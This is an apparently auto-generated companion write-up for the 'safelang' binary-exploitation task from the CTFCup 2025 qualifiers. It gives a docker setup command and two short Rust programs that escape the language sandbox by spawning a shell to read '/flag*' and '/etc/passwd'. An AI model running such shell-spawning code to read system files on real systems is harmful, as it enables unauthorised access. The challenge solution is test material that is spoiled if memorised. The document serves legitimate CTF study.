# safelang | pwn

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-827DD63253E71C6A`
> Repository: acisoru/ctfcup2025-quals
> Original path: tasks/pwn/safelang/Readme.md
> Source: https://github.com/acisoru/ctfcup2025-quals/blob/299f6cbd94b6f094eb4c8323d306c7478fdb799a/tasks/pwn/safelang/Readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Ctfcup 2025 Quals
**Difficulty:** 

## Description

В мрачной мгле недалекого будущего есть только memory-safety.

## Concept

В мрачной мгле недалекого будущего есть только memory-safety.

## Objective

Reproduce the documented solution for safelang | pwn and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
cd deploy
docker compose -p safelang up --build -d
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```rust
use std::process::{Command, CommandArgs};
fn main() {
    let mut process = Command::new("sh").arg("-c").arg("cat /flag*").spawn().unwrap().wait_with_output();
    print!("{:?}", process);
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```rust
extern crate std as asdf;

fn main() {
    let x = asdf::process::Command::new("/bin/sh").arg("-c").arg("cat /etc/passwd").output().unwrap().stdout;
    let x = String::from_utf8_lossy(&x);

    print(x);
}
```

## Source

- Repository: `acisoru/ctfcup2025-quals`
- Path: `tasks/pwn/safelang/Readme.md`
- Commit: `299f6cbd94b6f094eb4c8323d306c7478fdb799a`
- URL: https://github.com/acisoru/ctfcup2025-quals/blob/299f6cbd94b6f094eb4c8323d306c7478fdb799a/tasks/pwn/safelang/Readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
